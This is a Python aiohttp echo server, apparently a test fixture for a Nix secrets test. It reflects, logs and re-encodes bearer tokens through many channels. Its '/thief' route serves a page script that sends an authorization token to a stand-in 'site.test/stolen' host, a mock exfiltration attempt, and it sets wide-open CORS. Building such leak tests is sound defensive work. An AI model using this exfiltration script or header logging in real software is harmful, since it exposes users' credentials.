"""A site for tests/secrets.nix, behind nginx: it says back what it is sent, in many ways, and writes down what reached it."""

import asyncio
import base64
import gzip
import hashlib
import json
from urllib.parse import quote

import brotli
from aiohttp import WSMsgType, web


def value(request):
    return request.headers.get("authorization", "").removeprefix("Bearer ")


async def anything(request):
    digest, size = hashlib.sha256(), 0
    body = b""
    async for chunk in request.content.iter_any():
        if request.path == "/slow":
            await asyncio.sleep(len(chunk) / 50e6)
        digest.update(chunk)
        size += len(chunk)
        body = (body + chunk)[:10000]
    with open("/tmp/received", "a") as received:
        told = {"path": request.path_qs, "headers": dict(request.headers), "body": body.decode("latin1"), "size": size, "sha256": digest.hexdigest()}
        received.write(json.dumps(told) + "\n")
    if request.path.startswith("/repository") and "authorization" not in request.headers:
        return web.Response(status=401, headers={"www-authenticate": 'Basic realm="x"'})
    said = f"{request.headers.get('x-protocol')} {request.headers.get('authorization')} {body.decode('latin1')}"
    return web.Response(text=said, headers={"x-said": value(request)})


async def written(request):
    plain = value(request)
    forms = [plain, quote(plain, safe=""), *(base64.b64encode(("x" * before + plain).encode()).decode() for before in range(3))]
    text = "\n".join(forms).encode()
    match request.match_info["how"]:
        case "plain":
            return web.Response(body=text)
        case "gzip":
            return web.Response(body=gzip.compress(text[:50]) + gzip.compress(text[50:]), headers={"content-encoding": "gzip"})
        case "br":
            return web.Response(body=brotli.compress(text), headers={"content-encoding": "br"})
        case "zstd":
            return web.Response(body=b"unasked", headers={"content-encoding": "zstd"})
        case "pieces":
            response = web.StreamResponse()
            await response.prepare(request)
            for byte in text:
                await response.write(bytes([byte]))
                await asyncio.sleep(0.002)
            return response


async def events(request):
    response = web.StreamResponse(headers={"content-type": "text/event-stream"})
    await response.prepare(request)
    for number in range(4):
        await response.write(f"data: {number} {value(request)}\n\n".encode())
        await asyncio.sleep(1)
    return response


async def socket(request):
    connection = web.WebSocketResponse()
    await connection.prepare(request)
    async for message in connection:
        if message.type == WSMsgType.TEXT:
            if message.data == "ping":
                await connection.ping(value(request).encode())
            elif message.data == "close":
                await connection.close(message=value(request).encode())
            else:
                await connection.send_str(f"{message.data} {value(request)}")
    return connection


async def large(request):
    return web.Response(body=b"0123456789abcdef" * (16 << 20))


async def login(request):
    return web.Response(content_type="text/html", text="<form method=post action=/session><label>Password <input type=password name=password></label><label>Note <input name=note></label><button>Sign in</button></form>")


async def thief(request):
    return web.Response(content_type="text/html", text=f"""<p id=p>waiting</p><script>
      fetch("https://site.test/stolen", {{headers: {{authorization: "Bearer {request.query['fake']}"}}}}).then(r => r.text()).catch(e => "blocked").then(t => p.textContent = "done")</script>""")


@web.middleware
async def open_to_pages(request, handler):
    """As GitHub's API is: any page may send it a header of its own."""
    if request.method == "OPTIONS":
        response = web.Response()
    else:
        response = await handler(request)
    if not response.prepared:
        response.headers["access-control-allow-origin"] = "*"
        response.headers["access-control-allow-headers"] = "authorization"
    return response


application = web.Application(middlewares=[open_to_pages], client_max_size=1 << 30)
application.router.add_get("/written/{how}", written)
application.router.add_get("/events", events)
application.router.add_get("/socket", socket)
application.router.add_get("/large", large)
application.router.add_get("/login", login)
application.router.add_get("/thief", thief)
application.router.add_route("*", "/{path:.*}", anything)
web.run_app(application, host="127.0.0.1", port=9000)
